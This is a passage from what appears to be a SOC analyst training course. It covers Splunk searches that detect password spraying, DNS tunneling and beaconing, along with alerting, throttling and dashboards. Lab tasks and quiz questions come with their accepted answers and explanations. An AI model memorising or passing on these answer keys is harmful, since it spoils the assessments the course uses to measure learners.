| sort - accounts</pre>
<p><strong>Step 3: look at normal.</strong> On a quiet day the top of this table is a user who mistyped twice: accounts=1. Run it over the last 30 days and record the highest legitimate value, for example 3 (a shared kiosk where several people log on).</p>
<p><strong>Step 4: add the threshold and the context.</strong></p>
<pre>index=kestrel sourcetype=kestrel:winauth EventCode IN (4624, 4625)
| stats count(eval(EventCode=4625)) AS fails,
        count(eval(EventCode=4624)) AS successes,
        dc(TargetUserName) AS accounts,
        values(TargetUserName) AS tried BY IpAddress
| where accounts&gt;=10 AND fails&gt;=10
| lookup kestrel_assets ip AS IpAddress OUTPUT host, owner, dept
| table IpAddress, host, dept, accounts, fails, successes, tried</pre>
<p>The result on an attack day might look like this (made-up values):</p>
<pre class="data">IpAddress     host          dept      accounts  fails  successes  tried
10.30.9.41    KST-LT-0581   Plant 1   52        104    1          abrown cdavis ...</pre>
<p>One row, and it answers the analyst's first four questions without another search: which source, which machine, how wide, and whether it worked. The <code>successes</code> column needs care, though: it counts every successful logon from that IP, including the machine's own legitimate user. Before you call it a compromise, check which account succeeded and whether that account was also in the failure list.</p>
<p><strong>Step 5: write it down.</strong> Name, purpose, SPL, threshold and why, known false positives, and what Tier 1 does when it fires. Tomorrow you schedule it as an alert.</p>

<h4>Joining sources without join</h4>
<p>Beginners reach for <code>join</code> when they need data from two sourcetypes. It works, but it runs a subsearch with result limits, so it can silently drop rows, and it is slow. The more reliable pattern is to search both sourcetypes at once, line up the field names with <code>eval</code> or <code>coalesce</code>, and let <code>stats</code> do the joining:</p>
<pre>index=kestrel (sourcetype=kestrel:dns query=telemetry.bluefin-stats.test)
     OR (sourcetype=kestrel:proxy dest_host=telemetry.bluefin-stats.test)
| stats count(eval(sourcetype="kestrel:dns")) AS dns_lookups,
        count(eval(sourcetype="kestrel:proxy")) AS web_requests,
        min(_time) AS first_seen BY src_ip</pre>
<p>Each source contributes its events, <code>stats</code> groups them by the shared field, and you get one row per host showing both behaviors. This "stats as join" pattern scales to millions of events where <code>join</code> would hit its limits.</p>
<p>Field names are the obstacle. Windows calls the source address <code>IpAddress</code>, the firewall calls it <code>src_ip</code>, and another product calls it <code>SourceIP</code>. Splunk's <strong>Common Information Model</strong> (CIM) solves this by mapping every product's fields to shared names such as <code>src</code>, <code>dest</code>, <code>user</code> and <code>action</code>, so one search works across all of them. You will meet CIM data models on Wednesday.</p>

<h4>Choosing thresholds</h4>
<p>A threshold is a bet about what normal looks like. Pick it from data, not from instinct. Run the aggregate over a normal week first and look at the distribution: if the busiest legitimate source has 6 failures in ten minutes, a threshold of 10 leaves a margin. You can also let Splunk compute the baseline: <code>eventstats avg(count) AS avg, stdev(count) AS sd | where count &gt; avg + 3*sd</code> flags groups far above the mean. Then list the known exceptions, such as the vulnerability scanner KST-VSCAN-01 or the backup account, and decide whether to exclude them in the search or handle them in the runbook. Every exclusion is a blind spot, so write down why it exists.</p>

<h4>Five mistakes that produce wrong answers</h4>
<ol>
<li><strong>Counting the wrong thing.</strong> <code>count</code> when you meant <code>dc</code> turns "40 accounts" into "80 attempts" and hides a spray behind a brute-force label.</li>
<li><strong>Grouping by too many fields.</strong> <code>stats count BY IpAddress, TargetUserName</code> splits a spray into 40 rows of count 1 that never cross a threshold. Group by the thing that is constant in the attack (the source), and measure the thing that varies (the accounts).</li>
<li><strong>Losing <code>_time</code>.</strong> After <code>stats</code>, events are gone and so is <code>_time</code> unless you keep it with <code>min(_time)</code>, <code>max(_time)</code> or <code>BY _time</code> after <code>bin</code>. A detection without a time is hard to investigate.</li>
<li><strong>Case and type surprises in <code>where</code>.</strong> <code>where user="DLang"</code> will not match "dlang". Normalize with <code>lower()</code> first. Numbers stored as text sort as text (10 before 9) until converted with <code>tonumber()</code>.</li>
<li><strong>Silent truncation.</strong> <code>sort</code> without <code>0</code> stops at 10,000 rows, <code>top</code> stops at 10 values, and <code>timechart</code> folds extra series into OTHER. If a total looks too small, check for a limit.</li>
</ol>

<div class="callout"><strong>Exam tip:</strong> Know which aggregate fits which attack. Many failures for <em>one</em> account is brute force; few failures each across <em>many</em> accounts from one source is password spraying (distinct count); many destination ports from one source is scanning; regular intervals to one destination is beaconing. Questions often hand you a stats table and ask which attack it shows.</div>
<div class="callout"><strong>Analyst tip:</strong> Always ask "and then what?" A spray is bad; a spray followed by a 4624 from the same source is an incident. Add the success count to the same search so the answer is in one table.</div>
` },
      lab: {
        title: 'Eight detection searches on Monday\'s data',
        intro: `<p>Monday's quick read raised questions. Marcus Chen asks you to turn them into detection searches: each one should select the right events, aggregate them, and apply a threshold, and its output should name the thing to act on. Use the same <code>kestrel</code> index from yesterday in Kestrel Search, with the time picker on Monday 2027-01-25.</p>
<p><strong>Setup (about 5 minutes).</strong> The two lookups are already defined in Kestrel Search as <code>kestrel_assets</code> and <code>kestrel_ioc</code>. Open Kestrel Search from this lab and check both with <code>| inputlookup kestrel_ioc</code> and <code>| inputlookup kestrel_assets</code>: read the column names, because the lookup command needs them exactly. Save each detection with <strong>Save As > Report</strong> (for example <code>KST - Auth - Password spray from single source</code>); Wednesday's alerts start from these.</p>
<p>For task 5, try the rex pattern in the Kestrel Regex Tester first if it does not match: paste a few DNS names from the Events tab as test text.</p>`,
        steps: [
          { text: 'Open both lookups with | inputlookup kestrel_assets and | inputlookup kestrel_ioc, and note the field names you will match on.', min: 5 },
          { text: 'Tasks 1 and 2: write a password-spray detection on 4625 events that returns dc(TargetUserName) AS accounts and count BY IpAddress with where accounts>=10.', min: 8 },
          { text: 'Task 3: change the spray search\'s base to EventCode IN (4624, 4625) and add count(eval(EventCode=4625)) AS fails, count(eval(EventCode=4624)) AS successes, then search the 4624 events from the spraying IP and table _time, TargetUserName, ComputerName.', min: 8 },
          { text: 'Task 4: pipe the spraying IP into lookup kestrel_assets ip AS IpAddress OUTPUT host, owner, dept.', min: 6 },
          { text: 'Task 5: on kestrel:dns, use rex to extract the last two labels of query as domain, then stats dc(query) BY domain and sort descending.', min: 8 },
          { text: 'Task 6: eval qlen=len(query), where qlen>50, and count the events.', min: 6 },
          { text: 'Task 7: run the kestrel_ioc lookup against the DNS query field, keep matches with where isnotnull(ioc_type), and count distinct matching names.', min: 7 },
          { text: 'Task 8: run the streamstats beacon search on kestrel:proxy and read avg_gap and sd_gap for the top row.', min: 8 },
          { text: 'Save each detection with Save As > Report, titled KST - Category - What, and note beside it what it detects and why you chose the threshold (you need this for the Submit step).', min: 4 }
        ],
        tools: [{ id: 'regex', scenario: 'scratch', label: 'Open Kestrel Regex Tester' }],
        search: { datasets: ['w03-kestrel-winauth-2027-01-25', 'w03-kestrel-dns-2027-01-25', 'w03-kestrel-proxy-2027-01-25', 'w03-kestrel-assets', 'w03-kestrel-ioc'], query: '| inputlookup kestrel_ioc', earliest: '01/25/2027:00:00:00', latest: '01/26/2027:00:00:00' },
        files: [
          { name: 'kestrel_assets.csv', path: 'data/labs/w03/kestrel_assets.csv', note: 'Asset inventory lookup: ip, host, owner, dept, criticality.' },
          { name: 'kestrel_ioc.csv', path: 'data/labs/w03/kestrel_ioc.csv', note: 'Threat intelligence lookup: indicator, ioc_type, source, confidence, description.' },
          { name: 'kestrel-winauth-2027-01-25.csv', path: 'data/labs/w03/kestrel-winauth-2027-01-25.csv', note: 'Same file as Monday.' },
          { name: 'kestrel-dns-2027-01-25.csv', path: 'data/labs/w03/kestrel-dns-2027-01-25.csv', note: 'Same file as Monday.' },
          { name: 'kestrel-proxy-2027-01-25.csv', path: 'data/labs/w03/kestrel-proxy-2027-01-25.csv', note: 'Same file as Monday.' }
        ],
        data: `<p><strong>Expected output shapes</strong> (placeholders, not answers):</p>
<pre class="data">Spray detection (tasks 1-3)
IpAddress      fails   accounts   successes
(ip)           nn      nn         n

Asset enrichment (task 4)
IpAddress      host          owner              dept
(ip)           KST-...       (owner)            (dept)

Distinct names per domain (task 5)
domain                 unique_names
(domain)               nnn
kestrelmfg.example     nn

Beacon search (task 8)
src_ip        dest_host               count   avg_gap    sd_gap
(ip)          (name)                  nnn     nnn.nn     nn.nn</pre>
<p>Kestrel Search tips: build each search one pipe at a time and check the Statistics tab after each step. For task 8, run the beacon search from the lesson exactly as written; <code>sort 0 _time</code> before <code>streamstats</code> matters, because events arrive newest first.</p>`,
        tasks: [
          { q: 'Which source IP tried the most distinct accounts with failed logons?', accept: ['10.40.12.33'], hint: 'EventCode=4625 | stats dc(TargetUserName) AS accounts BY IpAddress | sort - accounts', explain: '10.40.12.33 failed against 39 different accounts; every other source failed against one (its own user). One source, many accounts, one or two attempts each is the signature of a password spray.' },
          { q: 'How many distinct account names did that source try?', accept: ['39', 'thirty-nine', 'thirty nine'], hint: 'Read the accounts column for that IP.', explain: 'dc(TargetUserName)=39: 34 real Kestrel accounts plus 5 names that do not exist (admin, helpdesk, scanner, test, training), which show SubStatus 0xC0000064. The attacker was using a guessed list, not the real directory.' },
          { q: 'Which account successfully logged on from the spraying IP?', accept: ['kpatel', 'kestrel\\kpatel'], hint: 'index=kestrel sourcetype=kestrel:winauth EventCode=4624 IpAddress=<the spraying IP from task 1> | table _time, TargetUserName, ComputerName', explain: 'kpatel logged on to KST-DC-01 at 09:16:24 UTC during the second spray round, then to KST-FS-01 at 09:31:04. A spray with a success is an incident: reset kpatel, check what was accessed on the file server, and escalate.' },
          { q: 'Use the asset lookup: what is the host name of the spraying IP?', accept: ['KST-LT-0733', 'kst-lt-0733.corp.kestrelmfg.example'], hint: '| lookup kestrel_assets ip AS IpAddress OUTPUT host, owner, dept', explain: 'kestrel_assets maps 10.40.12.33 to KST-LT-0733, a shared shipping laptop at Plant 2 (owner shared-plant2-shipping). Plant 2 has weaker monitoring, and a shared laptop with no named user is an attractive foothold. That host needs EDR triage now.' },
          { q: 'Which registered domain (last two labels) has the most unique query names in the DNS data?', accept: ['northwind-cdn.test'], hint: 'rex field=query "(?<domain>[^.]+\\.[^.]+)$" | stats dc(query) AS unique_names BY domain | sort - unique_names', explain: 'northwind-cdn.test has 137 unique names: 136 random 32-character hex labels under d.northwind-cdn.test plus metrics.northwind-cdn.test. The next domain, kestrelmfg.example, has 16. Hundreds of one-time names under one domain is DNS tunneling.' },
          { q: 'How many DNS queries are longer than 50 characters?', accept: ['136'], hint: 'eval qlen=len(query) | where qlen>50 | stats count', explain: '136 queries exceed 50 characters, and all are the TXT lookups from 10.10.30.57 to random names under d.northwind-cdn.test between 18:05 and 18:37 UTC. The longest legitimate name in the data is 44 characters, so 50 is a clean threshold for this environment.' },
          { q: 'How many distinct query names in the DNS data match an indicator in kestrel_ioc?', accept: ['2', 'two'], hint: 'lookup kestrel_ioc indicator AS query OUTPUT ioc_type | where isnotnull(ioc_type) | stats dc(query)', explain: 'Two names match exactly: metrics.northwind-cdn.test (queried by 10.10.30.57) and secure-invoice-review.example (queried by 10.10.20.15, dlang). None of the 136 tunnel names match, because the lookup is exact match and the IOC list has only the metrics FQDN. That gap is why task 5\'s rex approach matters.' },
          { q: 'To the nearest whole minute, what is the average interval between the beacon host\'s POST requests to its top destination?', accept: ['5', 'five', '5 minutes', '5 min', '5 mins', '5m', 'five minutes'], hint: 'The streamstats search in the lesson, BY src_ip, dest_host. Divide avg_gap by 60.', explain: '10.10.30.57 (bwells, KST-ENG-WS-007) sent 105 POSTs to metrics.northwind-cdn.test with an average gap of about 301 seconds and a standard deviation near 10 seconds: a 5-minute timer with jitter. Combined with the tunneling and the IOC match, this workstation is compromised.' }
        ]
      },
      check: { questions: [
        { q: 'A stats table shows one source IP with 1 or 2 failed logons each against 60 different accounts within 15 minutes. Which attack does this BEST indicate?', options: ['Brute force against a single account', 'Credential stuffing against the VPN', 'Password spraying', 'Kerberoasting'], answer: 2, explain: 'Few attempts per account across many accounts from one source is password spraying, designed to stay under lockout thresholds. Brute force concentrates on one account.' },
        { q: 'Which stats function should an analyst use to find how many different destination ports each source contacted?', options: ['dc(dest_port)', 'values(dest_port)', 'count(dest_port)', 'sum(dest_port)'], answer: 0, explain: 'dc() returns the number of distinct values. count would count connections, values lists the ports without a number, and summing port numbers is meaningless.' },
        { q: 'An analyst writes: ... | stats count BY src_ip | search count>=10. A colleague suggests | where count>=10 instead. Why is where the better choice here?', options: ['where is the only command that can filter results after a stats command', 'where runs on the indexers instead of the search head after stats, so it finishes faster', 'search cannot compare numbers, so count>=10 is treated as text', 'where evaluates an eval expression, the usual way to apply a threshold after stats'], answer: 3, explain: 'Both work on this simple case, but where evaluates an eval expression, can compare two fields, and makes the threshold explicit. After aggregation, where is the conventional threshold command.' },
        { q: 'An IOC list contains bad-cdn.test. DNS logs show many queries for a8f3.bad-cdn.test, but lookup ioc indicator AS query returns no matches. What is the MOST likely reason?', options: ['The DNS sourcetype is wrong, so the query field was never extracted', 'CSV lookups match the whole value exactly, so subdomains miss the entry', 'Lookups only work on indexed fields, and query is extracted at search time', 'The IOC list must be uploaded as JSON before lookup can read it'], answer: 1, explain: 'A CSV lookup compares the full field value. Extract the registered domain with rex and match on that, or configure a wildcard match type in the lookup definition.' },
        { q: 'Which SPL correctly creates a field with bytes_out converted to megabytes, rounded to one decimal place?', options: ['| where mb=bytes_out/1048576', '| stats mb=round(bytes_out/1024/1024, 1)', '| eval "mb"=round("bytes_out"/1048576, 1)', '| eval mb=round(bytes_out/1024/1024, 1)'], answer: 3, explain: 'eval creates fields. In eval "mb"=round("bytes_out"/1048576, 1) the double quotes turn bytes_out into the literal text "bytes_out", so the division fails. stats and where do not create fields this way.' },
        { q: 'A proxy search shows a workstation contacting one domain 140 times with an average gap of 900 seconds and a standard deviation of 4 seconds. What is the BEST next step?', options: ['Close it as normal browsing, since a person revisits favorite sites many times a day', 'Block all uncategorized sites company-wide before investigating further', 'Treat it as likely beaconing: find the process with EDR and check the domain', 'Increase the proxy log retention so the pattern can be studied over months'], answer: 2, explain: 'A nearly constant interval is machine behavior. Confirm which process makes the connections and check the destination before deciding. Blanket blocking without investigation is not the next step.' },
        { q: 'What does the expression (?<user>[a-z]+) do inside a rex command?', options: ['Creates a field named user from one or more lowercase letters', 'Matches the literal text "user" followed by lowercase letters', 'Keeps only the events where the user field is all lowercase', 'Renames the existing user field to the lowercase letters it holds'], answer: 0, explain: 'A named capture group (?<name>pattern) creates a field called name containing whatever the pattern matched.' },
        { q: 'An analyst wants each event to carry its source\'s average failure count so they can flag events far above it, without collapsing the events. Which command fits?', options: ['stats', 'eventstats', 'transaction', 'dedup'], answer: 1, explain: 'eventstats computes aggregates and adds them to each event. stats collapses events into a summary table.' },
        { q: 'A detection uses | bin _time span=10m | stats count BY _time, IpAddress | where count>=10. The vulnerability scanner KST-VSCAN-01 triggers it every night. What is the BEST tuning approach?', options: ['Raise the threshold to 1,000 so the scanner no longer crosses it', 'Delete the detection, since the scanner makes it unreliable', 'Exclude the scanner\'s IP in the search and document why', 'Change the span to 24 hours so nightly scans average out'], answer: 2, explain: 'A narrow, documented exclusion removes known noise without blinding the detection for everyone else. Raising the threshold or widening the window would hide real attacks.' },
        { q: 'Which search lists only the critical assets from the asset inventory lookup?', options: ['index=kestrel_assets criticality=critical', 'index=* | lookup kestrel_assets ip AS src_ip OUTPUT criticality | search criticality=critical', '| lookup kestrel_assets criticality=critical', '| inputlookup kestrel_assets | where criticality="critical"'], answer: 3, explain: 'inputlookup reads a lookup table as the start of a search. Lookups are not indexes, and the lookup command enriches events rather than listing a table.' }
      ] },
      submit: {
        prompt: 'Pick three of today\'s eight detections and write them up as detection specifications for Marcus Chen. For each: the SPL, the attack technique it detects (name and ATT&CK ID if you know it), the threshold and why you chose it based on the data, the known false positives at Kestrel, and what Tier 1 should do when it fires.',
        minWords: 250,
        rubric: ['Three detections with working SPL that select, aggregate and threshold', 'Each threshold is justified from what the data showed', 'Realistic false positives named for each', 'A clear first response for Tier 1 for each detection']
      }
    },
    {
      n: 3,
      title: 'Alerts, dashboards and fast searches',
      summary: 'transaction versus stats, tstats, saved searches, alerts with thresholds and throttling, and dashboards; replay the spray alert, then triage a queue of ten SIEM alerts by refining each alert search in Kestrel Search.',
      learn: { html: `
<p>A search you run once helps you. A search that runs itself every ten minutes and puts a ticket in the queue helps the whole SOC, at 3 a.m., when nobody is looking. Today covers the step from "I found it" to "we will always find it": saved searches, alerts, dashboards, and the two commands that decide whether those searches are fast enough to run on a schedule, <code>transaction</code> and <code>tstats</code>.</p>

<h4>transaction versus stats</h4>
<p><code>transaction</code> groups related events into one result, like a session. It adds two fields to each group: <code>duration</code> (seconds between the first and last event) and <code>eventcount</code>.</p>
<pre>index=kestrel sourcetype=kestrel:proxy src_ip=10.10.30.57
| transaction src_ip maxpause=10m
| table _time, duration, eventcount</pre>
<p>The options define where one group ends and the next begins:</p>
<table>
<tr><th>Option</th><th>Meaning</th></tr>
<tr><td><code>maxpause=10m</code></td><td>Start a new group when the gap between events exceeds 10 minutes.</td></tr>
<tr><td><code>maxspan=1h</code></td><td>No group may last longer than an hour from first to last event.</td></tr>
<tr><td><code>startswith=</code> / <code>endswith=</code></td><td>A group begins or ends at an event matching a condition, for example <code>startswith="EventCode=4624" endswith="EventCode=4634"</code> for a logon session.</td></tr>
<tr><td><code>maxevents</code></td><td>Maximum events per group. The default is 1,000, so a very long session is silently split.</td></tr>
</table>
<p>The cost: <code>transaction</code> runs on the search head, keeps groups in memory, and can drop (evict) groups when memory limits are reached. On large data it is slow and its results can be incomplete. <code>stats</code> runs in parallel on the indexers. The rule most SOCs follow: <strong>if the events share a field, use stats</strong>.</p>
<pre>index=kestrel sourcetype=kestrel:proxy src_ip=10.10.30.57 dest_host=metrics.northwind-cdn.test
| stats count AS eventcount, range(_time) AS duration, min(_time) AS start BY src_ip, dest_host</pre>
<p>That returns the same <code>duration</code> and <code>eventcount</code> for the beacon, faster. Use <code>transaction</code> only when the grouping depends on time gaps or start and end markers that <code>stats</code> cannot express, such as "split this host's activity into sessions separated by quiet periods," and keep the time range small when you do.</p>

<h4>tstats: searching the index instead of the events</h4>
<p>When Splunk indexes data it writes two things: the compressed raw events and a set of index files (tsidx files) that list every term and indexed field and where it occurs. A normal search reads both. <code>tstats</code> reads <strong>only the index files</strong>, which makes it many times faster, with one catch: it can only see <strong>indexed fields</strong>. Always available are <code>_time</code>, <code>index</code>, <code>sourcetype</code>, <code>host</code> and <code>source</code>.</p>
<pre>| tstats count where index=kestrel by sourcetype
| tstats latest(_time) AS last_seen where index=* by host
| tstats count where index=kestrel by _time span=1h, sourcetype</pre>
<p>The first is the quickest way to inventory what is in an index. The second answers a question every SOC must ask: <strong>which log sources have gone quiet?</strong> An attacker who stops a forwarder or clears a log makes the host disappear from this list, and a detection on "last_seen older than two hours for a critical server" catches it.</p>
<p>The big use of <code>tstats</code> is with <strong>data models</strong>. A data model is a CIM-normalized view of a type of data (Authentication, Network_Traffic, Web, DNS as part of Network_Resolution, Endpoint), and when a data model is <strong>accelerated</strong>, Splunk builds summary index files for its fields in the background. Then:</p>
<pre>| tstats summariesonly=true count from datamodel=Authentication
    where Authentication.action=failure
    by Authentication.src, Authentication.user
| rename Authentication.* AS *</pre>
<p>This counts failed logons from every product that maps to the Authentication model (Windows, VPN, Linux, cloud) in seconds, across weeks of data. <code>summariesonly=true</code> uses only the accelerated summaries, which is fastest but skips data that has not been summarized yet. Splunk Enterprise Security, Splunk's SIEM app, builds most of its correlation searches this way. As a Tier 1 analyst you will mostly read these searches rather than write them, so learn to recognize the shape: <code>| tstats ... from datamodel=X where X.field=value by X.field</code>.</p>

<h4>Saved searches, reports and macros</h4>
<p>Anything you run more than twice should be saved. From the search page, <strong>Save As &gt; Report</strong> stores the search with its time range and visualization. Reports have:</p>
<ul>
<li><strong>Permissions:</strong> private (only you), shared in the app, or global. A SOC's shared searches live in a team app with read access for analysts and write access for detection engineers.</li>
<li><strong>A schedule</strong>, if it should run on its own and email or store its results.</li>
<li><strong>Acceleration</strong>, for reports over long time ranges that use transforming commands.</li>
</ul>
<p>Kestrel Search has the first half of this: <strong>Save As > Report</strong> stores the SPL under a title in your progress, and the Reports page (app bar) reruns it with one click. It has no scheduler, so in the lab you run an alert's search yourself and work the tickets it would have produced.</p>
<p>A <strong>macro</strong> is a reusable piece of SPL, defined once in Settings &gt; Advanced search &gt; Search macros and called with backticks. If your team defines <code>kestrel_auth</code> as <code>index=kestrel sourcetype=kestrel:winauth</code>, then <code>\`kestrel_auth\` EventCode=4625 | stats count</code> works everywhere, and when the index name changes you fix it in one place. Macros can take arguments, for example a threshold. Mature SOCs put every index and sourcetype reference in macros for exactly this reason.</p>

<h4>Alerts</h4>
<p>An <strong>alert</strong> is a saved search plus a schedule, a trigger condition and actions. From the search page choose <strong>Save As &gt; Alert</strong>. The settings, and what a SOC decides for each:</p>
<table>
<tr><th>Setting</th><th>Options</th><th>Good practice</th></tr>
<tr><td>Alert type</td><td>Scheduled, or Real-time</td><td>Scheduled almost always. Real-time searches run continuously and hold resources; they are reserved for a few high-value cases.</td></tr>
<tr><td>Schedule</td><td>Every hour, day, week, or a cron expression</td><td><code>*/10 * * * *</code> means every 10 minutes. Spread heavy alerts across different minutes so they do not all start at :00.</td></tr>
<tr><td>Time range</td><td>The window each run searches</td><td>Match the schedule so windows neither overlap nor leave gaps: every 10 minutes, search <code>earliest=-10m@m latest=@m</code>. If logs arrive late, shift the window back: <code>earliest=-15m@m latest=-5m@m</code>.</td></tr>
<tr><td>Trigger condition</td><td>Number of results, hosts or sources compared to a value, or a custom condition</td><td>Put the threshold in the SPL (<code>where count&gt;=10</code>) and trigger on "number of results &gt; 0." The logic is then visible to anyone who reads the search.</td></tr>
<tr><td>Trigger</td><td>Once, or For each result</td><td>For each result when each row is a separate entity (an IP, an account) that needs its own ticket.</td></tr>
<tr><td>Throttle</td><td>Suppress for a period, optionally per field value</td><td>Suppress by the entity field (IpAddress) for a sensible period, so an ongoing attack makes one ticket, not one every ten minutes.</td></tr>
<tr><td>Actions</td><td>Add to Triggered Alerts, send email, webhook, log event, output to lookup; in Enterprise Security, create a notable event or add risk</td><td>Send to wherever the SOC works its queue (the ticketing system or SOAR, via webhook). Email alone gets lost.</td></tr>
</table>
<p><strong>Cron in one minute.</strong> A cron expression has five fields: minute, hour, day of month, month, day of week. <code>*/10 * * * *</code> runs at :00, :10, :20 and so on. <code>3-59/10 * * * *</code> runs at :03, :13, :23, which moves the job away from the moment when every other scheduled search starts. <code>15 6 * * 1-5</code> runs at 06:15 on weekdays, a sensible time for a daily summary report. When you shift the schedule, shift the time window with it so each run still covers a complete, non-overlapping slice.</p>
<p><strong>Throttling worked example.</strong> An alert runs every 10 minutes, triggers for each result, and throttles on <code>IpAddress</code> for 60 minutes. A spray from one IP crosses the threshold in the 13:20 window and again in the 14:00 window. The 13:30 run creates a notification for that IP and starts a 60-minute suppression, until 14:30. The 14:10 run finds the 14:00 row, but the same IP is still suppressed, so no second notification. A spray from a <em>different</em> IP would still alert, because throttling is per field value. Without throttling, the SOC would get two tickets for one attack; on a long attack, dozens.</p>
<p>Throttling has a cost: during the suppression window, the alert says nothing new about that entity. If the attack escalates from failures to a success, the second event is hidden. That is why "spray with success" is better as its own alert than as a variation of the spray alert.</p>
<p><strong>Every alert needs a write-up.</strong> At Kestrel, an alert is not accepted into production without: a name in the format <code>KST - Category - What</code> (for example <code>KST - Auth - Password spray from single source</code>), a description, an owner, a severity, the SPL, the schedule and time range, the trigger and throttle, the action, and a link to the runbook that tells Tier 1 what to do. An alert that fires without a runbook produces inconsistent work.</p>

<h4>What a good alert result looks like</h4>
<p>The Tier 1 analyst who receives the alert sees only its result rows, not your reasoning. Design the final <code>table</code> so the row itself starts the investigation. Compare two versions of the same spray alert:</p>
<pre class="data">Version A
IpAddress      count
10.30.9.41     52

Version B
first_seen  last_seen  IpAddress   host         dept     fails  accounts  successes  sample_accounts
08:42:10    08:49:38   10.30.9.41  KST-LT-0581  Plant 1  52     52        0          abrown, cdavis, dmiller ...</pre>
<p>Version A forces the analyst to rerun three searches before deciding anything. Version B answers when, where, how wide and whether it worked, and the asset lookup tells them which plant to call. The extra fields cost almost nothing at search time. A useful checklist for every alert's final table:</p>
<ul>
<li><strong>Time:</strong> first and last event, formatted with <code>strftime</code>, in UTC.</li>
<li><strong>Entity:</strong> the IP, user or host the alert is about, plus lookup context (host name, owner, criticality).</li>
<li><strong>Measure:</strong> the number that crossed the threshold, and the threshold itself if it is not obvious.</li>
<li><strong>Outcome:</strong> did anything succeed (a 4624, an HTTP 200, an allowed connection)?</li>
<li><strong>Pivot:</strong> enough values (accounts tried, URLs, ports) that the next search is obvious, using <code>values()</code> in the stats and, if the list can be long, <code>eval sample_accounts=mvindex(tried, 0, 4)</code> afterwards to keep the first five.</li>
</ul>
<p>The same thinking applies to the alert title and description: say what fired and why it matters in one line, because that line is what appears in the queue at 3 a.m.</p>

<h4>Dashboards</h4>
<p>A <strong>dashboard</strong> is a page of panels, each driven by a search. SOCs use them for two jobs: <strong>monitoring</strong> (a wall screen showing volumes and spikes) and <strong>triage</strong> (an analyst types an IP or user and every panel fills with that entity's activity).</p>
<p>Splunk has two dashboard frameworks. <strong>Dashboard Studio</strong> is the current one: you build it visually, and it is stored as a JSON definition with data sources and visualizations. <strong>Classic dashboards</strong> are stored as Simple XML; you will meet many of them in existing SOCs. Both support:</p>
<ul>
<li><strong>Panels</strong> with visualizations: single value (one number with a trend), line or column chart (from <code>timechart</code>), bar chart (from <code>stats ... BY</code>), table, and map.</li>
<li><strong>Inputs</strong>: a time picker, dropdowns and text boxes. Each input sets a <strong>token</strong>, and searches use it with dollar signs, for example <code>src_ip=$src_tok$</code>. Change the input and every panel reruns.</li>
<li><strong>Base and chain searches</strong>: one base search pulls the events once, and several panels post-process it. Four panels then cost one search instead of four. In Studio, this is a chain data source; in Classic, a panel's search refers to a base search by id.</li>
<li><strong>Drilldown</strong>: clicking a value opens a search or sets a token, so a triage dashboard can move from "top sources" to "everything from this source."</li>
</ul>
<p>A four-panel triage dashboard for Kestrel might look like this:</p>
<table>
<tr><th>Panel</th><th>Search (core)</th><th>Visualization</th></tr>
<tr><td>Failed logons over time</td><td><code>\`kestrel_auth\` EventCode=4625 | timechart span=10m count BY IpAddress limit=5</code></td><td>Column chart</td></tr>
<tr><td>Top blocked destination ports</td><td><code>sourcetype=kestrel:fw action=blocked | top limit=10 dest_port</code></td><td>Bar chart</td></tr>
<tr><td>Beacon candidates</td><td>The streamstats gap search from Tuesday</td><td>Table</td></tr>
<tr><td>IOC matches today</td><td>DNS events through the <code>kestrel_ioc</code> lookup</td><td>Single value plus table</td></tr>
</table>
<p>Design rules: put the most actionable panel top left, give every panel a title that is a question ("Which IPs are failing logons?"), use the time picker token in every search, and avoid real-time panels on shared search heads. A dashboard nobody uses is a cost; ask the shift what they look at first.</p>

<h4>Making searches fast enough to schedule</h4>
<p>A scheduled search that takes eight minutes cannot run every five. Splunk also limits how many scheduled searches run at once, and searches that cannot start in time are skipped, which means a detection silently did not run. Habits that keep searches fast:</p>
<ol>
<li>Specify <code>index</code>, <code>sourcetype</code> and a tight time range in the base search.</li>
<li>Filter on field values in the base search, not after a pipe.</li>
<li>Avoid leading wildcards (<code>*admin</code>) and broad free-text terms.</li>
<li>Use <code>fields</code> early to drop what you do not need.</li>
<li>Prefer <code>stats</code> to <code>transaction</code>, and the stats-as-join pattern to <code>join</code>. Subsearches are limited by default to 10,000 results and 60 seconds, and they truncate quietly.</li>
<li>Use <code>tstats</code> on indexed fields or accelerated data models when the question allows it.</li>
</ol>
<p>The <strong>Job Inspector</strong> (Job &gt; Inspect Job) shows how long each phase of a search took and how many events were scanned versus returned. If a search scans 40 million events to return 12, the base search is not filtering enough.</p>

<h4>Where Enterprise Security fits</h4>
<p>Many SOCs run <strong>Splunk Enterprise Security (ES)</strong> on top of Splunk. ES adds correlation searches (alerts written against CIM data models), <strong>notable events</strong> (the alert records analysts triage in the Incident Review page, with status, owner and urgency), asset and identity correlation (lookups like your <code>kestrel_assets</code>, applied automatically), and <strong>risk-based alerting</strong>, where many small detections add risk points to a user or host and only the accumulated score creates a notable event. The SPL skills from this week are exactly what you need to read and tune ES content.</p>

<div class="callout"><strong>Exam tip:</strong> Expect scenario questions about alert fatigue. The CySA+ answer is usually tuning, not turning off: adjust the threshold from a baseline, add a narrow documented exclusion, throttle by entity, or combine weak signals (risk-based alerting). Disabling a noisy detection outright is rarely the best answer.</div>
<div class="callout"><strong>Analyst tip:</strong> Before you save an alert, replay it over the last 7 to 30 days with the schedule's window logic (<code>bin _time span=10m</code> plus your threshold). Count how many times it would have fired. If the answer is 400, you have written a report, not an alert.</div>
` },
      lab: {
        title: 'Replay the spray alert, then work the Wednesday SIEM queue',
        intro: `<p>It is Wednesday 2027-01-27, 12:00 Central. Marcus Chen approved Tuesday's password-spray detection for production; before it goes live he wants to know how often it would fire and what throttling does (tasks 1 and 2, on Monday's data). Then the real work: Kestrel's Splunk alerts have been firing since last night, and ten tickets are waiting in the <strong>SIEM alert queue (Wednesday)</strong> in the SOC Console.</p>
<p>Each ticket shows the alert's result row, the rule that produced it, and some enrichment. Under <strong>Investigate</strong>, every ticket has a button that opens Kestrel Search with the alert's own search. That search only shows why the alert fired. Change it until the logs decide the ticket: widen or move the time range, remove the filter that hides the rest of the activity, group by a different field, add <code>| lookup kestrel_assets ip AS ... OUTPUT host, owner</code>, or search the same IP in another sourcetype. Then choose disposition, priority, technique and escalation, and quote your deciding search in the analyst note.</p>
